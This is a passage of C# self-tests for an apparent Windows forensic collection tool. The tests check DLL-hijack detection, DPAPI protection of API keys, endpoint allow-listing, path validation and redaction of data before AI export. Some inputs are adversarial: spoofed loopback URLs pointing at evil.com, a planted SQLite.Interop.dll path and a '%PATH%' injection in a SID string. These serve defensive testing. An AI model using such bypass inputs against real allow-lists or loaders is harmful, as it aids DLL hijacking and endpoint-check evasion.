                SignatureHelper.CodeLoadSignature os = SignatureHelper.VerifyForCodeLoad(system);
                if (os.Trusted)
                {
                    if (os.Chain.Count < 2 || os.Signer == null || os.Root == null) return false;
                    if (os.Root.Subject != os.Root.Issuer) return false;
                    if (FactStorePersistence.IsPinnedSqliteSignerRoot(os.Root.Thumbprint)) return false;
                    if (FactStorePersistence.MatchesSqliteSignerPin(os.Signer.SubjectName.RawData)) return false;
                }
                return true;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool Security_Sqlite_interop_appearing_after_validation_is_detected()
        {
            string dir = CreateTempDir("IRCollectSqliteAppear_");
            try
            {
                string managed = Path.Combine(dir, "System.Data.SQLite.dll");
                File.WriteAllBytes(managed, new byte[] { 0 });
                string side = Path.Combine(dir, "SQLite.Interop.dll");
                File.WriteAllBytes(side, new byte[] { 0 });
                var validated = new List<string> { side };
                if (FactStorePersistence.FindSqliteInteropCandidateNotIn(managed, validated) != null) return false;

                Directory.CreateDirectory(Path.Combine(dir, "x64"));
                string planted = Path.Combine(dir, "x64", "SQLite.Interop.dll");
                File.WriteAllBytes(planted, new byte[] { 0 });
                string found = FactStorePersistence.FindSqliteInteropCandidateNotIn(managed, validated);
                return string.Equals(found, planted, StringComparison.OrdinalIgnoreCase);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool Security_Sqlite_version_floor()
        {
            if (!FactStorePersistence.MeetsSqliteVersionFloor(new Version(1, 0, 118, 0))) return false;
            if (!FactStorePersistence.MeetsSqliteVersionFloor(new Version(2, 0, 0, 0))) return false;
            if (FactStorePersistence.MeetsSqliteVersionFloor(new Version(1, 0, 117, 0))) return false;
            if (FactStorePersistence.MeetsSqliteVersionFloor(null)) return false;
            return true;
        }

        private static bool Security_ConfigSecret_legacy_plaintext_reported_not_migrated_on_load()
        {
            string dir = CreateTempDir("IRCollectLegacyCfg_");
            try
            {
                string cfg = Path.Combine(dir, "config.ini");
                string encrypted = ConfigSecretProtection.ProtectForStorage("already-protected");
                string original = "AiApiKey=legacy-ai" + Environment.NewLine
                    + "UploadApiKey=" + encrypted + Environment.NewLine
                    + "VirusTotalApiKey=legacy-vt" + Environment.NewLine;
                File.WriteAllText(cfg, original, new UTF8Encoding(false));
                var pathField = typeof(ConfigManager).GetField("configPath",
                    BindingFlags.Instance | BindingFlags.NonPublic);
                if (pathField == null) return false;

                var cm = new ConfigManager();
                pathField.SetValue(cm, cfg);
                cm.Load();
                // Loading reports the plaintext keys by name but never rewrites config.ini: the tool may be
                // running on the host under investigation, where DPAPI would bind the keys to that host.
                IList<string> legacy = cm.GetLegacyPlaintextSecretKeys();
                if (legacy.Count != 2 || !legacy.Contains("AiApiKey") || !legacy.Contains("VirusTotalApiKey")) return false;
                if (File.ReadAllText(cfg) != original) return false;
                if (cm.Get("AiApiKey") != "legacy-ai") return false;

                // An explicit save encrypts the API key and drops the retired VirusTotal key.
                if (!cm.Save()) return false;
                var cm2 = new ConfigManager();
                pathField.SetValue(cm2, cfg);
                cm2.Load();
                if (cm2.GetLegacyPlaintextSecretKeys().Count != 0) return false;
                string disk = File.ReadAllText(cfg);
                if (disk.IndexOf("legacy-ai", StringComparison.Ordinal) >= 0) return false;
                if (disk.IndexOf("VirusTotalApiKey", StringComparison.OrdinalIgnoreCase) >= 0) return false;
                return cm2.Get("AiApiKey") == "legacy-ai" && cm2.Get("UploadApiKey") == "already-protected";
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool Security_ConfigSecret_dpapi_roundtrip_and_legacy()
        {
            string plain = "unit-test-secret-" + Guid.NewGuid().ToString("N");
            string enc = ConfigSecretProtection.ProtectForStorage(plain);
            if (string.IsNullOrEmpty(enc) || enc.IndexOf(ConfigSecretProtection.DpapiPrefix, StringComparison.Ordinal) != 0)
                return false;
            if (ConfigSecretProtection.UnprotectForUse(enc, "AiApiKey") != plain) return false;
            if (ConfigSecretProtection.UnprotectForUse("legacy-plain-key", "UploadApiKey") != "legacy-plain-key")
                return false;

            string dir = CreateTempDir("IRCollectDpapiCfg_");
            try
            {
                string cfg = Path.Combine(dir, "config.ini");
                var cm = new ConfigManager();
                var pathField = typeof(ConfigManager).GetField("configPath",
                    BindingFlags.Instance | BindingFlags.NonPublic);
                if (pathField == null) return false;
                pathField.SetValue(cm, cfg);
                cm.Set("AiApiKey", plain);
                if (!cm.Save()) return false;
                string disk = File.ReadAllText(cfg);
                if (disk.IndexOf("dpapi:", StringComparison.Ordinal) < 0) return false;
                var cm2 = new ConfigManager();
                pathField.SetValue(cm2, cfg);
                cm2.Load();
                if (cm2.Get("AiApiKey") != plain) return false;

                // The Settings dialog stays open when Save() reports failure, so a failed write must
                // return false: here config.ini points at a directory, which cannot be written as a file.
                string blocked = Path.Combine(dir, "blocked.ini");
                Directory.CreateDirectory(blocked);
                var cm3 = new ConfigManager();
                pathField.SetValue(cm3, blocked);
                cm3.Set("AiApiKey", plain);
                return !cm3.Save();
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool Security_BuildCmdExeWrappedCommandArguments()
        {
            string normal = Collector.CommandHelper.BuildCmdExeWrappedCommandArguments(
                @"C:\Windows\System32\chcp.com", @"C:\Windows\System32\reg.exe", "export HKLM\\SYSTEM x /y");
            if (normal.IndexOf("/d", StringComparison.Ordinal) < 0) return false;
            if (normal.IndexOf("/v:off", StringComparison.Ordinal) < 0) return false;
            if (normal.IndexOf("/s /c \"", StringComparison.Ordinal) < 0) return false;
            string spaced = Collector.CommandHelper.BuildCmdExeWrappedCommandArguments(
                @"D:\Win Root\System32\chcp.com", @"D:\Win Root\System32\reg.exe", "/?");
            if (spaced.IndexOf("\"/d", StringComparison.Ordinal) >= 0) return false;
            if (spaced.IndexOf("\"D:\\Win Root\\System32\\chcp.com\"", StringComparison.Ordinal) < 0) return false;
            if (spaced.IndexOf("\"D:\\Win Root\\System32\\reg.exe\"", StringComparison.Ordinal) < 0) return false;
            return true;
        }

        private static bool Security_Sqlite_preload_refusal_and_interop_path_gate()
        {
            string dir = CreateTempDir("IRCollectSqliteGate_");
            try
            {
                string managed = Path.Combine(dir, "System.Data.SQLite.dll");
                File.WriteAllText(managed, "stub");
                if (!FactStorePersistence.SqlitePreloadOverridePresent(managed, delegate(string n)
                {
                    return string.Equals(n, "PreLoadSQLite_64_Directory", StringComparison.OrdinalIgnoreCase) ? @"C:\temp" : null;
                }))
                    return false;
                string cfgPath = Path.Combine(dir, "System.Data.SQLite.dll.config");
                File.WriteAllText(cfgPath, "<configuration/>");
                if (!FactStorePersistence.SqlitePreloadOverridePresent(managed, delegate(string n) { return null; }))
                    return false;
                var allowed = new List<string> { Path.GetFullPath(Path.Combine(dir, "SQLite.Interop.dll")) };
                if (!FactStorePersistence.IsLoadedSqliteInteropModuleAllowed(allowed[0], allowed)) return false;
                if (FactStorePersistence.IsLoadedSqliteInteropModuleAllowed(Path.Combine(dir, "evil", "SQLite.Interop.dll"), allowed))
                    return false;
                if (FactStorePersistence.IsLoadedSqliteInteropModuleAllowed("C:\\any\\SQLite.Interop.dll", new List<string>()))
                    return false;
                return true;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool Security_EndpointGovernance_loopback_ip_parsing()
        {
            const string allow = "http://[::1]:8080/";
            Uri u;
            if (!Uri.TryCreate("http://[::1]:8080/x", UriKind.Absolute, out u)) return false;
            if (!EndpointGovernance.IsEndpointAllowed("http://[::1]:8080/x", allow)) return false;
            if (!Uri.TryCreate("http://[0000:0000:0000:0000:0000:0000:0000:0001]:8080/x", UriKind.Absolute, out u)) return false;
            if (!EndpointGovernance.IsLoopbackEndpoint(u)) return false;
            if (!EndpointGovernance.IsEndpointAllowed("http://127.5.6.7/", "http://127.5.6.7/")) return false;
            if (EndpointGovernance.IsEndpointAllowed("http://127.0.0.1.evil.com/", "http://127.0.0.1.evil.com/")) return false;
            if (!Uri.TryCreate("http://[::ffff:127.0.0.1]/", UriKind.Absolute, out u)) return false;
            if (EndpointGovernance.IsLoopbackEndpoint(u)) return false;
            if (!Uri.TryCreate("http://user@evil.com/", UriKind.Absolute, out u)) return false;
            if (EndpointGovernance.IsLoopbackEndpoint(u)) return false;
            return true;
        }

        private static bool Security_RegistrySid_collection_inclusion_length_gate()
        {
            if (RegistrySidHelper.ShouldCollectRegistryForLoadedUserSid("S-1-5-18")) return false;
            if (!RegistrySidHelper.ShouldCollectRegistryForLoadedUserSid("S-1-5-21-1-2-3-1001")) return false;
            if (RegistrySidHelper.ShouldCollectRegistryForLoadedUserSid("S-1-5-%PATH%")) return false;
            return true;
        }

        private static bool Security_ConfigSecret_preserve_ciphertext_on_unchanged_save()
        {
            const string cipher = "dpapi:QUJDREVGRw==";
            string resolved = ConfigSecretProtection.ResolveSecretForSave(cipher, ConfigSecretProtection.UiDecryptFailedPlaceholder, false, true);
            if (!string.Equals(resolved, cipher, StringComparison.Ordinal)) return false;
            resolved = ConfigSecretProtection.ResolveSecretForSave(cipher, "brand-new-key", false, true);
            return string.Equals(resolved, "brand-new-key", StringComparison.Ordinal);
        }

        private static bool Security_ConfigSecret_clear_and_save_flows()
        {
            const string cipher = "dpapi:QUJDREVGRw==";
            string r = ConfigSecretProtection.ResolveSecretForSave(cipher, "replacement-after-clear", true, false);
            if (!string.Equals(r, "replacement-after-clear", StringComparison.Ordinal)) return false;
            r = ConfigSecretProtection.ResolveSecretForSave(cipher, "", true, false);
            if (!string.Equals(r, "", StringComparison.Ordinal)) return false;
            r = ConfigSecretProtection.ResolveSecretForSave(cipher, ConfigSecretProtection.UiDecryptFailedPlaceholder, true, true);
            if (!string.Equals(r, "", StringComparison.Ordinal)) return false;
            r = ConfigSecretProtection.ResolveSecretForSave(cipher, ConfigSecretProtection.UiDecryptFailedPlaceholder, false, true);
            return string.Equals(r, cipher, StringComparison.Ordinal);
        }

        private static bool Security_MemoryHandoff_fully_qualified_paths()
        {
            string fp;
            string err;
            if (!MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"C:\Tools\WinPMEM.exe", out fp, out err)) return false;
            if (!MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\\fileserver\share\tool.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"G:tool.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\tool.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath("tool.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath("\"C:\\Tools\\x.exe\"", out fp, out err)) return false;
            if (!MemoryHandoffHelper.IsFullyQualifiedWindowsPath(@"D:\a\b.exe")) return false;
            if (MemoryHandoffHelper.IsFullyQualifiedWindowsPath(@"G:rel.exe")) return false;
            // Apostrophes are legal in file names; device / extended-length namespaces are not accepted.
            if (!MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"C:\Analyst's Tools\winpmem.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\\?\C:\Tools\x.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\\.\C:\Tools\x.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\\?\UNC\server\share\x.exe", out fp, out err)) return false;
            // A forward slash after the device marker is still a device namespace.
            if (MemoryHandoffHelper.IsFullyQualifiedWindowsPath(@"\\?/C:\Tools\x.exe")) return false;
            if (MemoryHandoffHelper.IsFullyQualifiedWindowsPath(@"\\./C:\Tools\x.exe")) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\\?/C:\Tools\x.exe", out fp, out err)) return false;
            if (MemoryHandoffHelper.TryResolveAbsoluteExternalToolPath(@"\\./C:\Tools\x.exe", out fp, out err)) return false;
            return true;
        }

        private static bool Security_ConfigManager_export_never_plaintext_secrets()
        {
            const string secret = "export-must-not-leak-plaintext";
            string dir = CreateTempDir("IRCollectCfgExport_");
            try
            {
                string live = Path.Combine(dir, "config.ini");
                File.WriteAllText(live, "AiApiKey=" + secret + Environment.NewLine + "UploadApiKey=legacy-plain" + Environment.NewLine, Encoding.UTF8);
                string exportPath = Path.Combine(dir, "exported.ini");
                var cm = new ConfigManager();
                var pathField = typeof(ConfigManager).GetField("configPath", BindingFlags.Instance | BindingFlags.NonPublic);
                if (pathField == null) return false;
                pathField.SetValue(cm, live);
                cm.Load();
                if (!cm.Export(exportPath)) return false;
                string exported = File.ReadAllText(exportPath);
                if (exported.IndexOf(secret, StringComparison.Ordinal) >= 0) return false;
                if (exported.IndexOf("legacy-plain", StringComparison.Ordinal) >= 0) return false;
                if (exported.IndexOf("VirusTotalApiKey", StringComparison.OrdinalIgnoreCase) >= 0) return false;
                return exported.IndexOf("dpapi:", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        // The ZIP compression, Event Log formatting budget and recent-file scan budget keys are editable in
        // Settings: they need ConfigManager defaults, and the Settings normalizers must keep collector semantics.
        private static bool Logger_writes_operator_log_under_product_name()
        {
            if (BuildInfo.LogFileName != "9SEC_EvidW.log") return false;
            if (BuildInfo.LogFileRelativePath != "logs\\9SEC_EvidW.log") return false;
            string marker = "selftest-log-marker-" + Guid.NewGuid().ToString("N");
            Logger.Info(marker);
            string path = Path.Combine(AppDomain.CurrentDomain.BaseDirectory ?? "", "logs", BuildInfo.LogFileName);
            if (!File.Exists(path)) return false;
            string text;
            using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            using (var sr = new StreamReader(fs))
                text = sr.ReadToEnd();
            return text.IndexOf(marker, StringComparison.Ordinal) >= 0;
        }

        private static bool ConfigManager_collection_tuning_keys_have_defaults_and_normalize()
        {
            var cm = new ConfigManager();
            foreach (string key in new[] { "CollectionZipCompression", "EventLogMessageFormatBudgetSeconds", "RecentFileScanMaxSeconds" })
                if (!cm.Settings.ContainsKey(key)) return false;
            if (ConfigManager.NormalizeZipCompression(null) != ConfigManager.ZipCompressionFastest) return false;
            if (ConfigManager.NormalizeZipCompression("bogus") != ConfigManager.ZipCompressionFastest) return false;
            if (ConfigManager.NormalizeZipCompression(" optimal ") != ConfigManager.ZipCompressionOptimal) return false;
            if (ConfigManager.NormalizeZipCompression("None") != ConfigManager.ZipCompressionNone) return false;
            if (ConfigManager.NormalizeZipCompression("NoCompression") != ConfigManager.ZipCompressionNone) return false;
            if (ConfigManager.NormalizeSecondsSetting("abc", 90, 3600) != 90) return false;
            if (ConfigManager.NormalizeSecondsSetting("-5", 90, 3600) != 90) return false;
            if (ConfigManager.NormalizeSecondsSetting("0", 90, 3600) != 0) return false;
            if (ConfigManager.NormalizeSecondsSetting(" 45 ", 90, 3600) != 45) return false;
            return ConfigManager.NormalizeSecondsSetting("999999", 90, 3600) == 3600;
        }

        private static bool Security_ConfigManager_export_readonly_live_config()
        {
            string dir = CreateTempDir("IRCollectCfgExportRo_");
            try
            {
                string live = Path.Combine(dir, "config.ini");
                File.WriteAllText(live, "AiApiKey=live-secret" + Environment.NewLine, Encoding.UTF8);
                File.SetAttributes(live, FileAttributes.ReadOnly);
                string exportPath = Path.Combine(dir, "exported_ro.ini");
                var cm = new ConfigManager();
                var pathField = typeof(ConfigManager).GetField("configPath", BindingFlags.Instance | BindingFlags.NonPublic);
                if (pathField == null) return false;
                pathField.SetValue(cm, live);
                cm.Load();
                bool ok = cm.Export(exportPath);
                File.SetAttributes(live, FileAttributes.Normal);
                if (!ok || !File.Exists(exportPath)) return false;
                string exported = File.ReadAllText(exportPath);
                if (exported.IndexOf("live-secret", StringComparison.Ordinal) >= 0) return false;
                return exported.IndexOf("dpapi:", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AiRedaction_basic_masks_collection_coverage_identity()
        {
            var live = new CollectionCoverageReport
            {
                Host = "SECRET-HOSTNAME",
                EvidenceId = "E-SECRET-001",
                CollectorUser = @"DOMAIN\secret.user",
                OverallStatus = "complete",
                CollectionModeProfile = CollectionModeProfileHelper.ForensicStrict,
                OperatorAcknowledgedRisks = true,
                OutputTargetClass = CollectionImpactPolicy.OutputSystemDisk,
                RestrictedSteps = new List<string> { CollectionImpactPolicy.DeepScanStep },
                SkippedByProfile = new List<string> { CollectionImpactPolicy.MemoryAcquisitionStep },
                Steps = new List<CollectionCoverageStep>()
            };
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                CollectionCoverage = live,
                FactSamples = new List<Fact>()
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            bool liveIntact =
                string.Equals(live.Host, "SECRET-HOSTNAME", StringComparison.Ordinal) &&
                string.Equals(live.EvidenceId, "E-SECRET-001", StringComparison.Ordinal) &&
                string.Equals(live.CollectorUser, @"DOMAIN\secret.user", StringComparison.Ordinal) &&
                string.Equals(live.CollectionModeProfile, CollectionModeProfileHelper.ForensicStrict, StringComparison.Ordinal) &&
                live.OperatorAcknowledgedRisks &&
                live.RestrictedSteps.SequenceEqual(new[] { CollectionImpactPolicy.DeepScanStep }) &&
                live.SkippedByProfile.SequenceEqual(new[] { CollectionImpactPolicy.MemoryAcquisitionStep });
            bool jsonRedacted =
                json.IndexOf("SECRET-HOSTNAME", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("E-SECRET-001", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("secret.user", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("[redacted]", StringComparison.OrdinalIgnoreCase) >= 0 &&
                json.IndexOf("\"collection_mode_profile\":\"ForensicStrict\"", StringComparison.Ordinal) >= 0 &&
                json.IndexOf("\"output_target_class\":\"system_disk\"", StringComparison.Ordinal) >= 0 &&
                json.IndexOf("Deep Scan (manual live action)", StringComparison.Ordinal) >= 0;
            return liveIntact && jsonRedacted;
        }

        private static bool AiRedaction_basic_masks_top_level_host_case_id()
        {
            var p = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                Host = "TOP-SHOST-99",
                CaseId = "CASE-TOP-001",
                FactSamples = new List<Fact>()
            };
            var copy = SummaryExport.CloneForSerialization(p);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            return string.Equals(p.Host, "TOP-SHOST-99", StringComparison.Ordinal) &&
                string.Equals(p.CaseId, "CASE-TOP-001", StringComparison.Ordinal) &&
                json.IndexOf("TOP-SHOST-99", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("CASE-TOP-001", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("\"host\":\"[redacted]\"", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static bool AiRedaction_basic_masks_memory_collector_user()
        {
            const string collector = @"ACME-DOMAIN\collector.operator";
            var acq = new MemoryAcquisitionRecord { ToolArgs = "x", Status = "complete", CollectorUser = collector };
            var pyld = new MemoryAnalysisRecord { Status = "skipped", Detail = "n/a", CollectorUser = collector };
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                MemoryAcquisition = acq,
                MemoryAnalysis = pyld,
                FactSamples = new List<Fact>()
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            bool liveOk = string.Equals(acq.CollectorUser, collector, StringComparison.Ordinal) &&
                string.Equals(pyld.CollectorUser, collector, StringComparison.Ordinal);
            bool jsonOk = json.IndexOf("ACME-DOMAIN", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("collector.operator", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("user_redacted", StringComparison.OrdinalIgnoreCase) >= 0;
            return liveOk && jsonOk;
        }

        private static bool AiRedaction_basic_masks_fact_details_unc_paths_live_untouched()
        {
            Fact live = CreateFact("F1", DateTime.UtcNow, "EventLog", "Observed", "Path", @"C:\Windows\System32\notepad.exe");
            const string secretDetails = @"Loaded module from \\FILESERVER01.contoso.lan\Shares\tools\payload.dll";
            live.Details = secretDetails;
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                FactSamples = new List<Fact> { live }
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            bool liveIntact = string.Equals(live.Details, secretDetails, StringComparison.Ordinal);
            bool jsonOk = json.IndexOf("FILESERVER01", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("path_redacted", StringComparison.OrdinalIgnoreCase) >= 0;
            return liveIntact && jsonOk;
        }

        private static bool AiRedaction_basic_masks_workflow_notes_paths_live_untouched()
        {
            const string notes = @"Reviewer: check C:\Cases\2026\Host-A\Evtx\Security.evtx before pivot.";
            var wf = new AnalystWorkflowState { Notes = notes, Hypothesis = "h" };
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                AnalystWorkflow = wf,
                FactSamples = new List<Fact>()
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            bool liveIntact = string.Equals(wf.Notes, notes, StringComparison.Ordinal);
            bool jsonOk = json.IndexOf(@"Cases\2026", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("path_redacted", StringComparison.OrdinalIgnoreCase) >= 0;
            return liveIntact && jsonOk;
        }

        private static bool AiRedaction_basic_masks_memory_toolargs_paths()
        {
            const string secretArgs = @"C:\Users\alice\AppData\Local\tool.exe --out D:\IR_Output\case1\memory.raw %USERPROFILE%\x";
            var acq = new MemoryAcquisitionRecord { ToolArgs = secretArgs, Status = "complete" };
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                MemoryAcquisition = acq,
                FactSamples = new List<Fact>()
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            bool liveArgsUnchanged = (acq.ToolArgs ?? "").IndexOf(@"C:\Users\alice", StringComparison.Ordinal) >= 0;
            bool jsonNoLeak =
                json.IndexOf(@"C:\Users\alice", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf(@"D:\IR_Output", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("path_redacted", StringComparison.OrdinalIgnoreCase) >= 0 &&
                json.IndexOf("env_redacted", StringComparison.OrdinalIgnoreCase) >= 0;
            return liveArgsUnchanged && jsonNoLeak;
        }

        private static bool AiRedaction_basic_masks_fact_store_inputs_live_untouched()
        {
            const string relativePath = "evidence/Users/alice/AppData/Local/Temp/process_list.csv";
            var liveInput = new FactStoreInputFingerprint
            {
                RelativePath = relativePath,
                Size = 123,
                MtimeUtc = DateTime.UtcNow.ToString("o"),
                Sha256 = new string('b', 64),
                NormalizerName = "Process"
            };
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                FactStoreBuildInputs = new List<FactStoreInputFingerprint> { liveInput },
                FactSamples = new List<Fact>()
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            return string.Equals(liveInput.RelativePath, relativePath, StringComparison.Ordinal) &&
                json.IndexOf("Users/alice", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("process_list.csv", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static bool AiRedaction_strict_clears_fact_samples()
        {
            var payload = new SummaryPayload
            {
                Host = "HOST01",
                CaseId = "CID",
                ExportSchema = "summary_v3",
                FactSamples = new List<Fact> { CreateFact("F1", DateTime.UtcNow, "USN", "Observed", "Path", @"C:\secret\x.txt") },
                EventHighlights = new List<string> { "hi" }
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Strict");
            string json = SummaryExport.Serialize(copy);
            return (copy.FactSamples == null || copy.FactSamples.Count == 0) &&
                json.IndexOf("HOST01", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("x.txt", StringComparison.OrdinalIgnoreCase) < 0;
        }

        private static bool AiRedaction_basic_masks_ipv4_in_highlights()
        {
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                EventHighlights = new List<string> { "User from 192.168.1.10 logged on" }
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "Basic");
            string json = SummaryExport.Serialize(copy);
            return json.IndexOf("192.168.1.10", StringComparison.OrdinalIgnoreCase) < 0 &&
                json.IndexOf("[ipv4]", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static bool AiRedaction_none_unchanged_highlight()
        {
            var payload = new SummaryPayload
            {
                ExportSchema = "summary_v3",
                EventHighlights = new List<string> { "User from 192.168.1.10 logged on" }
            };
            var copy = SummaryExport.CloneForSerialization(payload);
            SummaryPayloadAiRedactor.Apply(copy, "None");
            string json = SummaryExport.Serialize(copy);
            return json.IndexOf("192.168.1.10", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static CaseData CreateSyntheticCase(string host, params Fact[] facts)
        {
            var c = new CaseData();
            c.Hostname = host;
            c.CaseID = host + "_Case";
            c.ExtractPath = Path.Combine(Path.GetTempPath(), "IRCollectSyntheticCase_" + Guid.NewGuid().ToString("N"));
            c.CachePath = c.ExtractPath;
            c.FactStore = new FactStore();
            c.FactStore.CaseId = c.CaseID;
            c.FactStore.Hostname = c.Hostname;
            if (facts != null)
                c.FactStore.Facts.AddRange(facts);
            c.FactStore.BuildEntityIndex();
            return c;
        }

        private static Fact CreateFact(string id, DateTime time, string source, string action, params string[] entityPairs)
        {
            var fact = new Fact(id, time, source, action);
            FactTimeMetadata.Apply(fact, FactTimeMetadata.EventTimeKind, FactTimeMetadata.HighConfidence);
            fact.SourceFile = "synthetic.csv";
            fact.RawRef = "synthetic.csv:2";
            fact.ParseLevel = FactProvenanceMetadata.StructuredParseLevel;
            if (entityPairs != null)
            {
                for (int i = 0; i + 1 < entityPairs.Length; i += 2)
                    fact.AddEntity(entityPairs[i], entityPairs[i + 1]);
            }
            return fact;
        }

        private static bool HasEntity(Fact fact, string type, string value)
        {
            return CountEntities(fact, type, value) > 0;
        }

        private static int CountEntities(Fact fact, string type, string value)
        {
            if (fact == null || fact.EntityRefs == null) return 0;
            return fact.EntityRefs.Count(e =>
                e != null &&
                string.Equals(e.Type, type, StringComparison.OrdinalIgnoreCase) &&
                string.Equals(e.Value, value, StringComparison.OrdinalIgnoreCase));
        }

        private static bool JumpListNormalizer_ToFacts_emits_entities()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectJL_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.JumpListsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "Time,Source,AppId,Path,User,Details\n" +
                    "2020-01-02 03:04:05,Automatic,app123,C:\\Windows\\notepad.exe,DOMAIN\\alice,slot=1\n",
                    new UTF8Encoding(false));
                var facts = JumpListNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                if (!string.Equals(f.Source, JumpListNormalizer.SourceName, StringComparison.Ordinal))
                    return false;
                if (!string.Equals(f.Action, JumpListNormalizer.ActionJumpListDestinationObserved, StringComparison.Ordinal))
                    return false;
                if (!HasEntity(f, "Path", @"C:\Windows\notepad.exe"))
                    return false;
                if (!HasEntity(f, "User", @"DOMAIN\alice"))
                    return false;
                if (!HasEntity(f, "AppId", "app123"))
                    return false;
                return string.Equals(f.SourceFile, ArtifactNames.JumpListsCsv, StringComparison.OrdinalIgnoreCase);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool JumpListNormalizer_ToFacts_unc_derives_workstation_share()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectJLunc_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.JumpListsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "Time,Source,AppId,Path,User,Details\n" +
                    ",Automatic,app,\\\\FILESERVER\\tools\\x\\y.txt,user1,\n",
                    new UTF8Encoding(false));
                var facts = JumpListNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1)
                    return false;
                Fact f = facts[0];
                if (!HasEntity(f, "Workstation", "FILESERVER"))
                    return false;
                if (!HasEntity(f, "ShareName", "tools"))
                    return false;
                if (!HasEntity(f, "Path", @"\\FILESERVER\tools\x\y.txt"))
                    return false;
                return f.FallbackUsed;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool JumpListNormalizer_ToFacts_propagates_collector_fallback()
        {
            string dir = Path.Combine(Path.GetTempPath(), "IRCollectJLProv_" + Guid.NewGuid().ToString("N"));
            string csv = Path.Combine(dir, ArtifactNames.JumpListsCsv);
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(csv,
                    "Time,Source,AppId,Path,User,Details\n" +
                    "2020-01-02 03:04:05,Automatic,app,C:\\evidence.txt,user," +
                    "File: x.automaticDestinations-ms; Parser=OLE-CFB+Fallback; Fallback=true; ParserNote=CFB stream chain is cyclic.\n",
                    new UTF8Encoding(false));
                List<Fact> facts = JumpListNormalizer.ToFacts(csv);
                return facts.Count == 1 && facts[0].FallbackUsed &&
                    !string.IsNullOrWhiteSpace(facts[0].ParserNote) &&
